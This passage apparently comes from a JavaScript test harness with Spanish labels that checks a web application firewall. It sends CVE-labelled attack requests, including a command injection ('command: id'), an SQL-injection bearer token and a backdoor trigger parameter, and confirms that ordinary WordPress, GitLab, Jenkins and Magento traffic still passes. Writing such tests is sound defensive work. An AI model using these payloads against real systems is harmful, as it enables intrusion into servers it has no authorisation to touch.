  'CVE-2026-4020': ['/wp-json/gravitysmtp/v1/tests/mock-data?page=gravitysmtp-settings'],
  'CVE-2026-42271': JS('/mcp-rest/test/connection', { command: 'id' }),
  'CVE-2026-42208': H('/v1/models', { authorization: "Bearer sk-x' OR 1=1-- " }),
  'Puerta trasera': P('/', 'need_fuck=yes'),
  'CVE-2026-63030': JS('/wp-json/batch/v1', { requests: [{ path: '/wp/v2/posts' }, { path: '///', method: 'x' }] }),
}

/** Lo que de verdad le llega a esos programas, todos los días. */
const REAL = {
  'WordPress: entrar': P('/wp-login.php', 'log=ana&pwd=Clave2027x&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F'),
  'WordPress: editar': JS('/wp-json/wp/v2/posts/12?_locale=user', { title: 'Cómo usar PHP', content: '<!-- wp:paragraph --><p>Hola</p><!-- /wp:paragraph -->' }),
  'WordPress: latido': P('/wp-admin/admin-ajax.php', 'action=heartbeat&_nonce=a1b2&interval=60&has_focus=true'),
  'WordPress: editor de bloques en grupo': JS('/wp-json/batch/v1?_locale=user', { validation: 'require-all-validate', requests: [{ path: '/wp/v2/widgets/a', method: 'POST', body: {} }] }),
  'WordPress: recuperar la clave': P('/wp-login.php?action=lostpassword', 'user_login=ana%40x.co'),
  'LiteSpeed: visitante con caché': H('/', { cookie: '_lscache_vary=a1b2; wordpress_test_cookie=WP' }),
  'Elementor: cambiar la clave': P('/wp-admin/admin-ajax.php', 'action=elementor_ajax&_nonce=a&actions=%7B%7D'),
  'GitLab: olvidé mi clave': P('/users/password', 'authenticity_token=a&user%5Bemail%5D=ana%40x.co'),
  'Rails: lista de correos': P('/invitaciones', 'user%5Bemails%5D%5B%5D=ana%40x.co&user%5Bemails%5D%5B%5D=luis%40x.co'),
  'GitLab: subir imagen': ['/uploads/user', { method: 'POST', ...file('file', 'foto.jpg', '\xff\xd8\xff\xe0 JFIF') }],
  'Confluence: vista previa': JS('/rest/tinymce/1/macro/preview', { contentId: '1', macro: { name: 'widget', params: { url: 'https://www.youtube.com/watch?v=a', width: '400' } } }),
  'Confluence: crear página': P('/pages/docreatepage.action', 'title=Notas&wysiwygContent=%3Cp%3EHola%3C%2Fp%3E'),
  'Jira: estilos': ['/s/d41d8cd98f00b204/820001/abc/_/download/batch/com.atlassian.auiplugin/a.js'],
  'Jenkins: tarea': P('/job/web/build?delay=0sec', 'json=%7B%7D'),
  'Jenkins: página de la CLI': ['/cli/'],
  'Magento: carrito': JS('/rest/default/V1/guest-carts/a/estimate-shipping-methods', { address: { countryId: 'CO', region: 'Antioquia', postcode: '050001' } }),
  'Magento: pagar': JS('/rest/default/V1/guest-carts/a/payment-information', { email: 'ana@x.co', paymentMethod: { method: 'checkmo' }, billingAddress: { firstname: 'Ana', lastname: 'Díaz' } }),
  'Grafana: archivo público': ['/public/build/runtime.a1b2.js'],
  'Grafana: complemento': ['/public/plugins/alertlist/module.js'],
  'Livewire: actualizar': JS('/livewire/update', { _token: 'a', components: [{ snapshot: '{"data":{"n":1},"memo":{"id":"a","name":"contador"},"checksum":"x"}', updates: { n: 2 }, calls: [{ path: '', method: 'sumar', params: [] }] }] }),
  'Craft: buscar': ['/?p=blog/cocina&page=2'],
  'Roundcube: subir foto': ['/?_task=settings&_remote=1&_from=edit-identity&_id=1&_uploadid=upload1&_unlock=a&_action=upload', { method: 'POST', ...file('_file[]', 'a.png', 'x') }],
  'n8n: fórmula normal': JS('/rest/workflows', { nodes: [{ parameters: { value: '={{ $json.nombre.toUpperCase() }}' } }] }),
  'n8n: unir nodos': JS('/rest/workflows', { nodes: [{ parameters: { value: "={{ $('Webhook').item.json.body.total * 1.19 }}" } }] }),
  'Struts: subir archivo': ['/upload.action', { method: 'POST', ...file('upload', 'informe.pdf', '%PDF-1.7') }],
  'Ray: ver trabajos': ['/api/jobs/'],
  'Una bolsa de empleo': JS('/api/jobs/', { title: 'Desarrollador', entry: 'inmediata', salary: 5000000 }),
  'Solr: buscar': ['/tienda/buscar?q=zapatos&wt=json&rows=20'],
  'Plantilla con variables': JS('/api/plantillas', { html: 'Hola {{nombre}}, tu pedido {{pedido.id}} va en camino. {{#if urgente}}Hoy{{/if}}' }),
  'Plantilla: this en Handlebars': JS('/api/plantillas', { html: '{{#each items}}{{this.name}} x {{this.qty}}{{/each}}' }),
  'Una consulta con unix': ['/buscar?q=unix:+historia+y+comandos'],
  'Una ruta con session': ['/api/v1/session.sessions?limit=5'],
  'Subir con PUT': ['/archivos/informe.pdf', { method: 'PUT', body: '%PDF-1.7', raw: true, headers: { 'content-type': 'application/pdf' } }],
  'Amazon S3: firma': H('/archivos/a.png', { authorization: 'AWS4-HMAC-SHA256 Credential=AKIAEXAMPLE/20270101/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=abc' }),
  'Una terminal web propia': ['/terminal/42'],
  'Abrir un enlace': JS('/api/open-url', { url: 'https://ejemplo.co' }),
  'Un campo _from': ['/reportes?_from=2027-01-01&_to=2027-01-31'],
  'Contar de una falla': JS('/api/posts', { text: 'Actualicen GitLab: con /users/password mandaban el enlace a dos correos. También MOVEit y Openfire.' }),
  'Explicar código': JS('/api/posts', { text: 'En Struts el campo uploadFileName trae el nombre del archivo que subió el usuario.' }),
  'Kubernetes: ingress': JS('/apis/networking.k8s.io/v1/namespaces/a/ingresses', { kind: 'Ingress', metadata: { annotations: { 'nginx.ingress.kubernetes.io/auth-url': 'https://auth.ejemplo.co/verify' } } }),
  'Correo con comillas': P('/contacto', 'name=Ana&email=ana.diaz%2Btienda%40x.co&message=Hola,+mi+pedido+-+el+12+-+no+llega'),
}
/** Estas pasan: se ven igual que el uso normal del programa. Las arregla actualizarlo, no el WAF. */
const SAME = {
  'CVE-2021-22205': 'el código va dentro de una imagen',
  'CVE-2023-32243': 'el mismo formulario con que se cambia la clave',
  'CVE-2023-46747': 'es para el puerto de administración de F5',
  'CVE-2023-48022': 'mandar un trabajo es para lo que sirve Ray',
  'CVE-2024-10924': 'la misma ruta de la versión corregida',
  'CVE-2024-23897': 'la misma ruta de la consola de Jenkins',
  'CVE-2024-25600': 'la misma ruta del editor de Bricks',
  'CVE-2024-28000': 'el robot del complemento manda la misma cookie',
  'CVE-2025-11953': 'es para un servidor de desarrollo',
  'CVE-2025-5777': 'el login normal, sin un valor',
  'CVE-2025-61882': 'la misma ruta del configurador',
  'CVE-2026-132165': 'la misma página con que se instala Drupal',
  'CVE-2026-39987': 'la misma terminal que abre su dueño',
  'CVE-2026-63030': 'la misma ruta del editor de WordPress',
}
const run = async (list, want) => {
  const bad = []
  const all = Object.entries(list)
  for (let i = 0; i < all.length; i += 20) await Promise.all(all.slice(i, i + 20).map(async ([name, ask]) => { const s = await call(ask); if (!want(s)) bad.push(`${name} (${s})`) }))
  return [all.length, bad]
}
const [many, miss] = await run(ATTACKS, (s) => s === 403 || s === 404 || s === 400 || s === 429)
console.log(`fallas detenidas ${many - miss.length}/${many}`); miss.forEach((m) => console.log('  PASA', m, SAME[m.split(' ')[0]] ?? '← nueva'))
const scans = Object.fromEntries([...NONE].filter((u) => !MISSING.includes(u)).map((u) => [u, [u]]))
const [looks, lost] = await run(scans, (s) => s === 403)
console.log(`escaneos de honeypot detenidos ${looks - lost.length}/${looks}`); lost.forEach((m) => console.log('  PASA', m))
const [gone, angry] = await run(Object.fromEntries(MISSING.map((u) => [u, [u]])), (s) => s === 404)
console.log(`lo que no existe y no es un ataque ${gone - angry.length}/${gone}`); angry.forEach((m) => console.log('  DAÑA', m))
const [uses, hurt] = await run(REAL, (s) => s === 200)
console.log(`uso real sin tocar ${uses - hurt.length}/${uses}`); hurt.forEach((m) => console.log('  DAÑA', m))
waf.kill(); app.close()
const fresh = miss.filter((m) => !SAME[m.split(' ')[0]])
console.log(fresh.length + hurt.length + lost.length + angry.length ? 'hay fallas' : 'todo bien')
process.exit(fresh.length + hurt.length + lost.length + angry.length ? 1 : 0)
